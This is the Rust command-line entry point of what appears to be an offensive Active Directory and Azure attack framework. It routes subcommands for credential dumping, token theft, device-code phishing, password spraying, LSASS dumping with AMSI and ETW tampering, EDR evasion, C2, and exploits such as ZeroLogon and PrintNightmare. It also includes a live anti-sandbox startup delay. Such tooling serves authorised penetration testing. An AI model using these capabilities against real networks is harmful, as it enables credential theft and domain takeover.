    /// Dump DCC2 cached domain credentials
    Dcc2 {
        /// Path to SECURITY registry hive
        #[arg(long, required = true)]
        security: String,
        /// Path to SYSTEM registry hive
        #[arg(long, required = true)]
        system: String,
    },
    /// Offline NTDS.dit parse (ESE database -> domain hashes)
    ///
    /// Impacket secretsdump parity for the "steal the dit + SYSTEM offline"
    /// workflow. Parses the ESENT page tree, decrypts the PEK list (RC4
    /// legacy + WS2016+ AES), and emits secretsdump-format hash lines plus
    /// Kerberos AES keys / WDigest / cleartext from supplementalCredentials.
    #[command(alias = "ntds")]
    NtdsDit {
        /// Path to NTDS.dit (or an esentutl-cleaned copy)
        #[arg(short, long, required = true)]
        ntds: String,
        /// Path to the SYSTEM registry hive (extracts the boot key)
        #[arg(long)]
        system: Option<String>,
        /// Boot key as 32 hex chars (overrides --system)
        #[arg(long)]
        bootkey: Option<String>,
        /// Write secretsdump-format output to file (default: stdout only)
        #[arg(short, long)]
        output: Option<String>,
        /// Include tombstoned (deleted) records
        #[arg(long)]
        include_deleted: bool,
    },
    /// Export the domain DPAPI backup key from a live DC via LSARPC
    ///
    /// Remote equivalent of `lsadump::backupkeys` / Impacket `dpapi.py backupkeys`.
    /// Requires an elevated account on the target domain controller.
    #[command(alias = "backupkey", alias = "dpapi-backupkeys")]
    Backupkeys {
        /// Domain controller hostname or IP
        #[arg(short, long, required = true)]
        target: String,
        /// Directory to write <guid>.pvk and <guid>.der files
        #[arg(long = "export-dir")]
        export_dir: Option<String>,
    },
    /// Derive inter-realm Kerberos trust keys (lsadump::trust helper)
    ///
    /// Accepts a clear-text trust password or a raw LSA_AUTH_INFORMATION blob
    /// and prints the AES256/AES128/RC4 keys for the inter-realm krbtgt account.
    #[command(alias = "trust-keys")]
    Trust {
        /// Clear-text trust password
        #[arg(long = "clear-password")]
        clear_password: Option<String>,
        /// Hex-encoded LSA_AUTH_INFORMATION blob or UTF-16LE clear password
        #[arg(long = "auth-hex")]
        auth_hex: Option<String>,
        /// Source (trusting) domain DNS name
        #[arg(long = "from-domain", required = true)]
        from_domain: String,
        /// Target (trusted) domain DNS name
        #[arg(long = "to-domain", required = true)]
        to_domain: String,
    },
}

// ----------------------------------------------------------
// Azure AD / Entra ID attack sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum AzureAction {
    /// Enumerate hybrid identity configuration
    Enum,
    /// Seamless SSO abuse -- Silver Ticket for Azure AD Kerberos
    SeamlessSso,
    /// Golden SAML -- forge arbitrary SAML tokens with ADFS signing cert
    GoldenSaml {
        /// ADFS signing certificate (base64-encoded PFX or PEM)
        #[arg(long)]
        signing_cert: Option<String>,
        /// ADFS signing certificate private key (base64)
        #[arg(long)]
        signing_key: Option<String>,
        /// IdP entity ID (defaults to <https://sts.windows.net/{tenant_id}/>)
        #[arg(long)]
        idp_entity_id: Option<String>,
    },
    /// PRT theft -- extract Primary Refresh Token from a compromised session
    PrtTheft,
    /// Managed Identity token theft -- extract token from Azure VM IMDS
    ManagedIdentityToken,
    /// Extract Entra Connect credentials
    EntraConnectExtract,
    /// Azure App Registration credential abuse
    AppRegistrationAbuse,
    /// Device Code phishing -- trick users into approving MFA token requests
    DeviceCodePhish,
}

// ----------------------------------------------------------
// Attack graph sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum GraphAction {
    /// Build attack graph from LDAP enumeration
    Build,
    /// View attack graph (BloodHound-style JSON viewer)
    View {
        /// Input graph JSON file(s)
        #[arg(short, long, required = true)]
        input: Vec<String>,
    },
    /// Launch web GUI for interactive graph exploration
    Gui {
        /// Input graph JSON file(s)
        #[arg(short, long, required = true)]
        input: Vec<String>,
        /// Web server port
        #[arg(long, default_value = "8080")]
        port: u16,
    },
    /// Display tree view of the attack graph
    Tree {
        /// Input graph JSON file(s)
        #[arg(short, long, required = true)]
        input: Vec<String>,
    },
    /// Find shortest attack path between two nodes
    Path {
        /// Source node (sAMAccountName)
        #[arg(short, long, required = true)]
        from: String,
        /// Target node (sAMAccountName)
        #[arg(short, long, required = true)]
        to: String,
    },
    /// Find all paths to Domain Admin
    PathToDa {
        /// Starting node (sAMAccountName)
        #[arg(short, long, required = true)]
        from: String,
    },
    /// Print graph statistics
    Stats,
    /// Export graph in various formats
    Export {
        /// Output file path
        #[arg(short, long, required = true)]
        output: String,
        /// Export in BloodHound JSON format
        #[arg(long)]
        bloodhound: bool,
    },
}

// ----------------------------------------------------------
// Shell completion targets
// ----------------------------------------------------------

#[derive(Debug, Clone, Copy, clap::ValueEnum)]
enum CompletionShell {
    Bash,
    Fish,
    Zsh,
    PowerShell,
    Elvish,
}

// ----------------------------------------------------------
// Main
// ----------------------------------------------------------

fn main() -> ExitCode {
    // Spawn on a thread with 8 MB stack -- the CLI parser with 28 subcommands
    // and nested enums can exceed the default 1 MB stack in debug builds.
    let thread = match std::thread::Builder::new()
        .stack_size(8 * 1024 * 1024)
        .spawn(|| -> i32 {
            // Anti-emulation: short startup delay to evade basic sandbox heuristics.
            // Randomised 500-1500ms to defeat deterministic skip logic.
            let delay = (std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_millis()
                % 1000
                + 500) as u64;
            if delay > 0 {
                std::thread::sleep(std::time::Duration::from_millis(delay));
            }
            match tokio::runtime::Builder::new_multi_thread()
                .enable_all()
                .build()
            {
                Ok(rt) => rt.block_on(async_main()),
                Err(e) => {
                    banner::print_fail(&format!("Failed to build tokio runtime: {}", e));
                    1
                }
            }
        }) {
        Ok(h) => h,
        Err(e) => {
            banner::print_fail(&format!("Failed to spawn main thread: {}", e));
            return ExitCode::from(1);
        }
    };

    match thread.join() {
        Ok(exit_code) => ExitCode::from(exit_code as u8),
        Err(_) => {
            banner::print_fail("Main thread panicked");
            ExitCode::from(1)
        }
    }
}

async fn async_main() -> i32 {
    if let Err(e) = install_rustls_provider() {
        banner::print_fail(&e);
        return 1;
    }

    let mut cli = Cli::parse();
    if cli.insecure_tls {
        overthrone_core::tls_policy::set_insecure_tls(true);
    }

    // Load TOML config and merge into Cli.
    //
    // Precedence (highest to lowest):
    // 1. CLI flag / clap `env` binding (already merged into `cli` by `Cli::parse()`)
    // 2. Active profile (`<config_dir>/profiles/<NAME>.toml`, if --profile or OT_PROFILE is set)
    // 3. Main config.toml (loaded from --config path, OT_CONFIG, or XDG search)
    // 4. Built-in default (encoded as the `None` variants of each field)
    //
    // We load both the main config and the active profile; the profile is
    // applied on top of the main config so any fields the profile sets
    // override the main config. CLI flags still win over both.
    let main_config = cli_config::load_config(cli.config.as_deref()).ok();
    let active_profile = cli
        .profile
        .clone()
        .or_else(|| cli_config::active_profile().ok().flatten());
    let profile_config = match active_profile.as_deref() {
        Some(name) => match cli_config::load_profile(name) {
            Ok(cfg) => Some(cfg),
            Err(e) => {
                tracing::warn!("Failed to load profile '{}': {}", name, e);
                None
            }
        },
        None => None,
    };

    if let Some(profile) = profile_config {
        tracing::info!(
            "Loaded profile '{}' (overrides main config for unset fields)",
            active_profile.as_deref().unwrap_or("")
        );
        apply_config_layer(&mut cli, &profile, "profile");
    }
    if let Some(config) = main_config {
        apply_config_layer(&mut cli, &config, "config");
    }

    // `ldap3` logs a WARN when the DC resets the socket while the client is
    // unbinding/closing it (e.g. "socket receive error: ... forcibly closed").
    // That is a normal teardown, but it reads like a failure after every LDAP
    // search, so keep only genuine errors from that crate. Our own LDAP
    // diagnostics are unaffected; set RUST_LOG to override.
    let filter = match cli.verbose {
        0 => "warn,ldap3=error",
        1 => "info,ldap3=error",
        2 => "debug,ldap3=error",
        _ => "trace,ldap3=error",
    };

    if cli.json_log {
        fmt()
            .with_env_filter(
                EnvFilter::try_from_default_env().unwrap_or_else(|_| EnvFilter::new(filter)),
            )
            .with_target(false)
            .json()
            .init();
    } else {
        fmt()
            .with_env_filter(
                EnvFilter::try_from_default_env().unwrap_or_else(|_| EnvFilter::new(filter)),
            )
            .with_target(false)
            .compact()
            .init();
    }

    banner::print_banner();

    if cli.modules {
        let modules = compiled_modules();
        println!("Compiled features: {}", modules.join(", "));
        return 0;
    }

    // Register all built-in modules (core + extended CME-style)
    // This ensures `ovt module list` returns available modules.
    ovt_modules::register_core_modules().await;
    modules_ext::register_extended_modules().await;

    match *cli.command {
        Commands::Wizard { args } => {
            if let (Some(dc), Some(domain), Some(user), Some(pass)) =
                (&cli.dc_host, &cli.domain, &cli.username, &cli.password)
            {
                let config = commands::wizard_killchain::WizardConfig {
                    dc_host: dc.clone(),
                    domain: domain.clone(),
                    username: user.clone(),
                    password: pass.clone(),
                    target_hosts: vec![],
                    output_dir: cli.outfile.clone(),
                    ldaps: false,
                    use_hash: cli.nt_hash.is_some(),
                };
                let mut wizard = commands::wizard_killchain::KillchainWizard::new(config);
                match wizard.run().await {
                    Ok(_) => 0,
                    Err(e) => {
                        banner::print_fail(&format!("Killchain wizard error: {}", e));
                        1
                    }
                }
            } else {
                match commands::wizard::run(args.clone()).await {
                    Ok(_) => 0,
                    Err(e) => {
                        banner::print_fail(&format!("Wizard error: {}", e));
                        1
                    }
                }
            }
        }
        Commands::Session { ref action } => {
            match commands::session::run(commands::session::SessionArgs {
                action: action.clone(),
            }) {
                Ok(_) => 0,
                Err(e) => {
                    banner::print_fail(&format!("Session error: {}", e));
                    1
                }
            }
        }
        Commands::Ccach { ref action } => commands::ccache::run(commands::ccache::CcacheArgs {
            action: action.clone(),
        }),
        Commands::Config { ref action } => {
            match commands::config::run(commands::config::ConfigArgs {
                action: action.clone(),
            }) {
                Ok(_) => 0,
                Err(e) => {
                    banner::print_fail(&format!("Config error: {}", e));
                    1
                }
            }
        }
        #[cfg(feature = "reaper")]
        Commands::Reaper {
            ref modules,
            page_size,
        } => cmd_reaper(&cli, modules.clone(), page_size).await,
        #[cfg(feature = "reaper")]
        Commands::Snaffler { page_size } => cmd_snaffler(&cli, page_size).await,
        #[cfg(feature = "reaper")]
        Commands::Enum {
            ref target,
            ref filter,
            include_disabled,
        } => cmd_enum(&cli, *target, filter.clone(), include_disabled).await,
        #[cfg(feature = "reaper")]
        Commands::Powerview { ref action } => cmd_powerview(&cli, action.clone()).await,
        Commands::Guid { ref action } => cmd_guid(action.clone()),
        #[cfg(feature = "hunter")]
        Commands::Kerberos { ref action } => cmd_kerberos(&cli, action.clone()).await,
        #[cfg(feature = "hunter")]
        Commands::DescribeTicket {
            ref ticket,
            ref format,
        } => commands_impl::cmd_describe_ticket(&cli, ticket, Some(format)).await,
        Commands::Smb { ref action } => cmd_smb(&cli, action.clone()).await,
        Commands::Exec {
            ref method,
            ref target,
            ref command,
            ref target_ip,
        } => cmd_exec(&cli, method.clone(), target, command, target_ip.as_deref()).await,
        Commands::Graph {
            ref file,
            ref action,
        } => cmd_graph(&cli, file.as_deref(), action.clone()).await,
        #[cfg(feature = "hunter")]
        Commands::Spray {
            ref password,
            ref userlist,
            use_ldap,
            delay,
            jitter,
            concurrency,
        } => {
            // Resolve user list: local -U flag > global --user-list > LDAP > embedded
            let effective_userlist = userlist.as_deref().or(cli.user_list.as_deref());
            // Resolve user:pass pairs from global --user-pass-list if provided
            let effective_user_pass = cli.user_pass_list.as_deref();
            cmd_spray(
                &cli,
                password,
                effective_userlist,
                effective_user_pass,
                use_ldap,
                delay,
                jitter,
                concurrency,
            )
            .await
        }

        Commands::Dump {
            ref target,
            ref source,
            ref user,
        } => commands_impl::cmd_dump(&cli, target, *source, user.as_deref()).await,
        Commands::DumpLsass {
            ref output,
            method,
            pid,
            no_etw_suppress,
        } => {
            commands_impl::cmd_dump_lsass(&cli, output.as_deref(), method, pid, !no_etw_suppress)
                .await
        }
        Commands::Doctor { ref checks } => {
            let checks_opt = if checks.is_empty() {
                None
            } else {
                Some(checks.clone())
            };
            commands::doctor::run(checks_opt, cli.dc_host.as_deref()).await
        }
        Commands::Playbook { ref action } => match action {
            commands::playbook::PlaybookAction::List => commands::playbook::cmd_list(),
            commands::playbook::PlaybookAction::Show { name } => commands::playbook::cmd_show(name),
        },
        #[cfg(feature = "scribe")]
        Commands::Report {
            ref input,
            ref output,
            ref format,
        } => commands_impl::cmd_report(&cli, input, output, format.clone()).await,
        #[cfg(feature = "forge")]
        Commands::Forge { ref action } => commands_impl::cmd_forge(&cli, action).await,
        #[cfg(feature = "reaper")]
        Commands::Crack {
            ref hash,
            ref file,
            ref mode,
            ref wordlist,
            max_candidates,
            hashcat,
        } => {
            commands_impl::cmd_crack(
                &cli,
                hash.as_deref(),
                file.as_deref(),
                mode.clone(),
                wordlist.as_deref(),
                max_candidates,
                hashcat,
            )
            .await
        }
        Commands::Rid {
            start_rid,
            end_rid,
            null_session,
        } => commands_impl::cmd_rid(&cli, start_rid, end_rid, null_session).await,
        #[cfg(feature = "reaper")]
        Commands::Move {
            ref action,
            ref poison_ip,
            respond,
        } => commands_impl::cmd_move(&cli, action, poison_ip.as_deref(), respond).await,
        Commands::Gpp {
            ref file,
            ref cpassword,
        } => commands_impl::cmd_gpp(&cli, file.as_deref(), cpassword.as_deref()).await,
        #[cfg(feature = "reaper")]
        Commands::Laps { ref computer } => commands_impl::cmd_laps(&cli, computer.as_deref()).await,
        #[cfg(feature = "reaper")]
        Commands::ShadowCred { ref action } => commands_impl::cmd_shadow_cred(&cli, action).await,
        #[cfg(feature = "reaper")]
        Commands::Assess { ref modules } => commands_impl::cmd_assess(&cli, modules).await,
        Commands::BloodHound { ref action } => commands_impl::cmd_bloodhound(&cli, action).await,
        Commands::Secrets { ref action } => commands_impl::cmd_secrets(&cli, action).await,
        #[cfg(feature = "relay")]
        Commands::Ntlm { ref action } => cmd_ntlm(&cli, action.clone()).await,
        #[cfg(feature = "forge")]
        Commands::Adcs { ref action } => commands_impl::cmd_adcs(&cli, action).await,
        Commands::Shell {
            ref target,
            ref shell_type,
        } => commands_impl::cmd_shell(&cli, target, shell_type).await,
        Commands::Sccm { ref action } => commands_impl::cmd_sccm(&cli, action).await,
        Commands::Scan {
            ref targets,
            ref ports,
            ref scan_type,
            timeout,
            ldap,
            smb,
            no_ldap,
            no_smb,
            ad_only,
        } => {
            commands_impl::cmd_scan(
                &cli,
                targets,
                ports,
                scan_type,
                timeout,
                ldap && !no_ldap,
                smb && !no_smb,
                ad_only,
            )
            .await
        }
        Commands::Rpc { ref action } => commands::rpc::cmd_rpc(&cli, action.clone()).await,
        Commands::Ldap { ref action } => commands::ldap::cmd_ldap(&cli, action.clone()).await,
        Commands::Adws { ref action } => commands::adws::cmd_adws(&cli, action.clone()).await,
        Commands::Nxc {
            protocol,
            ref targets,
            only_positive,
            ref modules,
            list_modules,
            ref module_options,
            ref query,
            ref database,
            ref get_file,
            ref put_file,
        } => {
            let extras = commands::nxc::NxcExtras {
                module_options: module_options.clone(),
                query: query.clone(),
                database: database.clone(),
                get_file: get_file.clone(),
                put_file: put_file.clone(),
            };
            commands::nxc::cmd_nxc(
                &cli,
                protocol,
                targets.clone(),
                only_positive,
                modules.clone(),
                list_modules,
                extras,
            )
            .await
        }
        Commands::Mssql {
            ref action,
            ref proxy,
        } => cmd_mssql(&cli, action.clone(), proxy.as_deref()).await,
        #[cfg(feature = "viewer")]
        Commands::Tui {
            ref domain,
            crawl,
            ref load,
        } => commands_impl::cmd_tui(&cli, domain, crawl, load.as_deref()).await,

        // --- NEW: Plugin handler -----------------------------
        Commands::Plugin { ref action } => {
            let mut plugin_registry = PluginRegistry::new();
            let ctx = make_plugin_context(&cli);
            commands_impl::cmd_plugin(&cli, &mut plugin_registry, &ctx, action.clone()).await
        }

        // --- Module handler ----------------------------------
        Commands::Module { ref action } => match action {
            ModuleAction::List { category } => {
                commands_impl::cmd_module_list(&cli, category.as_deref()).await
            }
            ModuleAction::Info { name } => commands_impl::cmd_module_info(&cli, name.clone()).await,
            ModuleAction::Run {
                name,
                target,
                params,
            } => {
                commands_impl::cmd_module_run(&cli, name.clone(), target.clone(), params.clone())
                    .await
            }
            ModuleAction::RunParallel {
                name,
                targets,
                params,
                concurrency,
            } => {
                commands_impl::cmd_module_run_parallel(
                    &cli,
                    name.clone(),
                    targets.clone(),
                    params.clone(),
                    *concurrency,
                )
                .await
            }
        },

        // --- NEW: C2 handler ---------------------------------
        Commands::C2 { ref action } => {
            let mut c2_manager = C2Manager::new();
            commands_impl::cmd_c2(&mut c2_manager, action.clone()).await
        }

        // --- ACL abuse handler -------------------------------
        Commands::Acl { ref action } => cmd_acl(&cli, action.clone()).await,

        // --- GPO abuse handler -------------------------------
        Commands::Gpo { ref action } => cmd_gpo(&cli, action.clone()).await,

        // --- Azure AD attack handler -------------------------
        Commands::Azure { ref action } => commands_impl::cmd_azure(&cli, action).await,

        // --- Credential Guard check handler ------------------
        Commands::Cg { ref target } => cmd_cg(&cli, target).await,

        // --- EDR evasion handler -----------------------------
        Commands::Edr { ref action } => cmd_edr(&cli, *action).await,

        // --- CVE exploit handler -----------------------------
        Commands::Exploit { ref action } => cmd_exploit(&cli, action.clone()).await,

        // --- Windows Vault extraction (mimikatz vault::list + vault::cred) ---
        Commands::Vault {
            ref backup_key_file,
            all,
        } => commands_impl::cmd_vault(&cli, backup_key_file.as_deref(), all).await,

        // --- Browser credential extraction ---
        Commands::Browser {
            ref browsers,
            ref backup_key_file,
            ref profile_dir,
            all,
        } => {
            commands_impl::cmd_browser(
                &cli,
                browsers,
                backup_key_file.as_deref(),
                profile_dir.as_deref(),
                all,
            )
            .await
        }

        // --- Wi-Fi credential extraction ---
        Commands::Wifi {
            ref backup_key_file,
            ref profiles_dir,
            all,
        } => {
            commands_impl::cmd_wifi(
                &cli,
                backup_key_file.as_deref(),
                profiles_dir.as_deref(),
                all,
            )
            .await
        }

        // --- dMSA/gMSA abuse (BadSuccessor + Golden dMSA) ---
        Commands::Dmsa { ref action } => commands_impl::cmd_dmsa(&cli, action).await,

        // --- Certighost CA chase fallback (CVE-2026-54121) ---
        Commands::Certighost {
            ref ca_server,
            ref ces_url,
            ref template,
            ref subject,
            ref san,
            dry_run,
        } => {
            commands_impl::cmd_certighost(
                &cli,
                ca_server,
                ces_url.as_deref(),
                template,
                subject.as_deref(),
                san.as_deref(),
                dry_run,
            )
            .await
        }

        // --- DirSync OBJECT_SECURITY stealth enumeration ---
        Commands::Dirsync {
            ref base_dn,
            include_sd,
            page_size,
            full,
        } => {
            commands_impl::cmd_dirsync(&cli, base_dn.as_deref(), include_sd, page_size, full).await
        }

        // --- Certifried (CVE-2022-26923) ADCS privilege escalation ---
        Commands::AddComputer {
            ref name,
            ref password,
            ref container,
            delete,
        } => {
            commands_impl::cmd_add_computer(
                &cli,
                name,
                password.as_deref(),
                container.as_deref(),
                delete,
            )
            .await
        }
        Commands::Certifried {
            ref ca_url,
            ref target_dc_fqdn,
            ref computer_name,
            ref computer_password,
            ref template,
            cleanup,
        } => {
            commands_impl::cmd_certifried(
                &cli,
                ca_url,
                target_dc_fqdn,
                computer_name.as_deref(),
                computer_password.as_deref(),
                template,
                cleanup,
            )
            .await
        }

        // --- DCOMexec lateral movement ---
        Commands::Dcomexec {
            ref target,
            ref command,
            ref arguments,
            method,
            timeout,
        } => commands_impl::cmd_dcomexec(&cli, target, command, arguments, method, timeout).await,

        // --- DCShadow rogue DC push ---
        Commands::Dcshadow {
            ref target_dc,
            ref domain,
            ref computer_name,
            ref computer_password,
            ref site_name,
            ref listener_ip,
            listener_port,
            dry_run,
            no_cleanup,
            ref objects,
        } => {
            commands_impl::cmd_dcshadow(
                &cli,
                target_dc,
                domain,
                computer_name,
                computer_password.as_deref(),
                site_name,
                listener_ip,
                listener_port,
                dry_run,
                no_cleanup,
                objects.as_deref(),
            )
            .await
        }

        // --- Local credential dumpers ---
        Commands::LocalCreds {
            dumper,
            ref output,
            all,
            pid,
            suppress_etw,
            patch_amsi,
            max_size_mb,
        } => {
            commands_impl::cmd_local_creds(
                &cli,
                dumper,
                output.as_deref(),
                all,
                pid,
                suppress_etw,
                patch_amsi,
                max_size_mb,
            )
            .await
        }

        // --- Sherlock vulnerability enumeration ---
        Commands::Sherlock {
            ref os_version,
            ref build_number,
            ref installed_kbs,
            ref cves,
            format,
        } => {
            commands_impl::cmd_sherlock(
                &cli,
                os_version.as_deref(),
                *build_number,
                installed_kbs,
                cves,
                format.into(),
            )
            .await
        }

        // --- Windows event log ops (MS-EVEN) ---
        Commands::Events { ref action } => commands_impl::cmd_events(&cli, action).await,

        // --- ZeroLogon (CVE-2020-1472) ---
        Commands::Zerologon { ref action } => commands_impl::cmd_zerologon(&cli, action).await,

        // --- PrintNightmare (CVE-2021-1675 / CVE-2021-34527) ---
        Commands::Printnightmare { ref action } => {
            commands_impl::cmd_printnightmare(&cli, action).await
        }

        // --- Shell completion generation ---------------------
        Commands::Completions {
            shell,
            output: ref completion_output,
        } => {
            let clap_shell = match shell {
                CompletionShell::Bash => ClapShell::Bash,
                CompletionShell::Fish => ClapShell::Fish,
                CompletionShell::Zsh => ClapShell::Zsh,
                CompletionShell::PowerShell => ClapShell::PowerShell,
                CompletionShell::Elvish => ClapShell::Elvish,
            };
            let mut cmd = Cli::command();
            if let Some(path) = completion_output.as_deref() {
                match std::fs::File::create(path) {
                    Ok(mut f) => {
                        clap_generate(clap_shell, &mut cmd, "ovt", &mut f);
                        eprintln!("Completions written to: {}", path);
                    }
                    Err(e) => {
                        banner::print_fail(&format!("Failed to create file '{}': {}", path, e));
                        return 1;
                    }
                }
            } else {
                clap_generate(clap_shell, &mut cmd, "ovt", &mut std::io::stdout());
            }
            0
        }
    }
}

// ----------------------------------------------------------
// NEW: Plugin Context Helper
// ----------------------------------------------------------

/// Merge one layer of config (either the active profile or the main
/// `config.toml`) into the `Cli` struct. Only fields the user did not
/// set via CLI flag or clap `env` binding are touched. Strings are
/// guarded by `is_none()`; numeric/bool fields are guarded by their
/// "default" sentinel (verbose == 0, dry_run/json_log == false,
/// stdout_format == Text, auth_method == Password).
///
/// `layer_label` is just used for tracing when we warn about an
/// invalid enum value.
fn apply_config_layer(cli: &mut Cli, config: &cli_config::CliConfig, layer_label: &str) {
    if cli.dc_host.is_none() {
        cli.dc_host = config.dc_host.clone();
    }
    if cli.domain.is_none() {
        cli.domain = config.domain.clone();
    }
    if cli.username.is_none() {
        cli.username = config.username.clone();
    }
    if cli.password.is_none() {
        cli.password = config.password.clone();
    }
    if cli.nt_hash.is_none() {
        cli.nt_hash = config.nt_hash.clone();
    }
    if cli.ticket.is_none() {
        cli.ticket = config.ticket.clone();
    }
    if cli.pkinit_cert.is_none() {
        cli.pkinit_cert = config.pkinit_cert.clone();
    }
    if cli.pkinit_key.is_none() {
        cli.pkinit_key = config.pkinit_key.clone();
    }
    if cli.outfile.is_none() {
        cli.outfile = config.outfile.clone();
    }
    if cli.user_list.is_none() {
        cli.user_list = config.user_list.clone();
    }
    if cli.pass_list.is_none() {
        cli.pass_list = config.pass_list.clone();
    }
    if cli.user_pass_list.is_none() {
        cli.user_pass_list = config.user_pass_list.clone();
    }
    if cli.verbose == 0
        && let Some(v) = config.verbose
    {
        cli.verbose = v;
    }
    if !cli.dry_run
        && let Some(v) = config.dry_run
    {
        cli.dry_run = v;
    }
    if !cli.json_log
        && let Some(v) = config.json_log
    {
        cli.json_log = v;
    }
    if cli.stdout_format == OutputFormat::Text
        && let Some(ref fmt) = config.stdout_format
    {
        match fmt.parse::<OutputFormat>() {
            Ok(parsed) => cli.stdout_format = parsed,
            Err(_) => tracing::warn!(
                "Ignoring invalid stdout_format '{}' from {} (expected: text|json|csv)",
                fmt,
                layer_label
            ),
        }
    }
    if cli.auth_method == AuthMethod::Password
        && let Some(ref m) = config.auth_method
    {
        match m.parse::<AuthMethod>() {
            Ok(parsed) => cli.auth_method = parsed,
            Err(_) => tracing::warn!(
                "Ignoring invalid auth_method '{}' from {} (expected: password|hash|ticket)",
                m,
                layer_label
            ),
        }
    }
}

fn make_plugin_context(cli: &Cli) -> PluginContext {
    let domain = cli.domain.clone().unwrap_or_else(|| "local".to_string());
    PluginContext {
        domain,
        dc_ip: cli.dc_host.clone(),
        credentials: None,
        graph: Arc::new(RwLock::new(AttackGraph::new())),
        state: Arc::new(RwLock::new(HashMap::new())),
        log_prefix: "cli".to_string(),
    }
}

// ----------------------------------------------------------
// Helpers
// ----------------------------------------------------------

pub fn require_creds(cli: &Cli) -> std::result::Result<Credentials, i32> {
    let creds = resolve_credentials_from_cli(cli).map_err(|e| {
        banner::print_fail(&format!("Auth error: {}", e));
        1
    })?;
    creds.into_iter().next().ok_or_else(|| {
        banner::print_fail("No credentials resolved");
        1
    })
}

/// Retrieve credentials if available without terminating on missing arguments
fn require_creds_silent(cli: &Cli) -> std::result::Result<Credentials, String> {
    let creds = resolve_credentials_from_cli(cli)?;
    creds
        .into_iter()
        .next()
        .ok_or_else(|| "No credentials resolved".to_string())
}

/// Resolve all credentials from CLI args, supporting credential lists.
/// Returns a Vec of Credentials to iterate over.
fn require_creds_list(cli: &Cli) -> std::result::Result<Vec<Credentials>, i32> {
    resolve_credentials_from_cli(cli).map_err(|e| {
        banner::print_fail(&format!("Auth error: {}", e));
        1
    })
}

pub(crate) fn resolve_credentials_from_cli(
    cli: &Cli,
) -> std::result::Result<Vec<Credentials>, String> {
    let domain = cli.domain.as_deref().unwrap_or("");
    auth::resolve_credentials(
        domain,
        cli.username.as_deref(),
        cli.password.as_deref(),
        cli.nt_hash.as_deref(),
        cli.ticket.as_deref(),
        Some(cli.auth_method.clone()),
        cli.user_list.as_deref(),
        cli.pass_list.as_deref(),
        cli.user_pass_list.as_deref(),
    )
}

/// Require credentials for operations that need domain and DC access
/// but not a specific username. Used by spray operations.
fn require_dc_only_creds(cli: &Cli) -> std::result::Result<String, i32> {
    match cli.domain.as_deref() {
        Some(domain) => Ok(domain.to_string()),
        None => {
            banner::print_fail("--domain is required");
            Err(1)
        }
    }
}

pub fn require_dc(cli: &Cli) -> std::result::Result<String, i32> {
    cli.dc_host.clone().ok_or_else(|| {
        banner::print_fail("--dc-host is required");
        1
    })
}

#[cfg(feature = "reaper")]
fn make_reaper_config(
    cli: &Cli,
    creds: Credentials,
    dc: String,
    modules: Vec<String>,
    page_size: u32,
) -> std::result::Result<ReaperConfig, i32> {
    let domain = match cli.domain.clone() {
        Some(d) => d,
        None => {
            banner::print_fail("--domain is required");
            return Err(1);
        }
    };
    let base_dn = ReaperConfig::base_dn_from_domain(&domain);

    Ok(ReaperConfig {
        dc_ip: dc,
        domain,
        base_dn,
        username: creds.username.clone(),
        password: creds.password().map(str::to_string),
        nt_hash: creds.nthash().map(str::to_string),
        modules,
        page_size,
        use_ldaps: false,
    })
}

// ----------------------------------------------------------
// Command handlers (existing -- kept as-is)
// ----------------------------------------------------------

// cmd_reaper
#[cfg(feature = "reaper")]
async fn cmd_reaper(cli: &Cli, modules: Vec<String>, page_size: u32) -> i32 {
    let creds = match require_creds(cli) {
        Ok(c) => c,
        Err(e) => return e,
    };

    let dc = match cli.dc_host.clone() {
        Some(d) => d,
        None => {
            banner::print_fail("--dc-host is required");
            return 1;
        }
    };

    let config = match make_reaper_config(cli, creds, dc, modules, page_size) {
        Ok(c) => c,
        Err(e) => return e,
    };

    match overthrone_reaper::runner::run_reaper(&config).await {
        Ok(_) => 0,
        Err(e) => {
            banner::print_fail(&format!("Reaper error: {}", e));
            1
        }
    }
}

#[cfg(feature = "reaper")]
async fn cmd_snaffler(cli: &Cli, page_size: u32) -> i32 {
    banner::print_module_banner("SNAFFLER");

    let creds = match require_creds(cli) {
        Ok(c) => c,
        Err(e) => return e,
    };
    let dc = match require_dc(cli) {
        Ok(d) => d,
        Err(e) => return e,
    };
    let config = match make_reaper_config(cli, creds, dc, vec!["snaffler".to_string()], page_size) {
        Ok(c) => c,
        Err(e) => return e,
    };

    match overthrone_reaper::snaffler::run_snaffler(&config).await {
        Ok(findings) => {
            if matches!(cli.stdout_format, OutputFormat::Json) {
                let json = serde_json::to_string_pretty(&findings)
                    .unwrap_or_else(|e| format!("{{\"error\":\"serialization failed: {e}\"}}"));
                println!("{json}");
                if let Some(path) = &cli.outfile
                    && let Err(e) = std::fs::write(path, &json)
                {
                    eprintln!("warn: failed to write output file '{}': {}", path, e);
                }
                return 0;
            }

            if findings.is_empty() {
                banner::print_info("No sensitive files matched the Snaffler patterns");
            } else {
                banner::print_success(&format!("Found {} sensitive files", findings.len()));
                for finding in &findings {
                    println!(
                        " [S{}] \\\\{}\\{}\\{} - {} ({} bytes)",
                        finding.severity,
                        finding.hostname,
                        finding.share,
                        finding.path,
                        finding.reason,
                        finding.size
                    );
                }
                if let Some(path) = &cli.outfile {
                    let json = serde_json::to_string_pretty(&findings).unwrap_or_default();
                    if let Err(e) = std::fs::write(path, &json) {
                        eprintln!("warn: failed to write output file '{}': {}", path, e);
                    }
                }
            }
            0
        }
        Err(e) => {
            banner::print_fail(&format!("Snaffler error: {}", e));
            1
        }
    }
}

#[cfg(feature = "reaper")]
async fn cmd_powerview(cli: &Cli, action: PowerViewAction) -> i32 {
    match action {
        PowerViewAction::Users {
            identity,
            filter,
            include_disabled,
        } => {
            cmd_enum(
                cli,
                EnumTarget::Users,
                identity.or(filter),
                include_disabled,
            )
            .await
        }
        PowerViewAction::Computers {
            filter,
            include_disabled,
        } => cmd_enum(cli, EnumTarget::Computers, filter, include_disabled).await,
        PowerViewAction::Groups { group, filter } => {
            cmd_enum(cli, EnumTarget::Groups, group.or(filter), false).await
        }
        PowerViewAction::Trusts => cmd_enum(cli, EnumTarget::Trusts, None, false).await,
        PowerViewAction::Spns => cmd_enum(cli, EnumTarget::Spns, None, false).await,
        PowerViewAction::Asrep => cmd_enum(cli, EnumTarget::Asrep, None, false).await,
        PowerViewAction::Delegations => cmd_enum(cli, EnumTarget::Delegations, None, false).await,
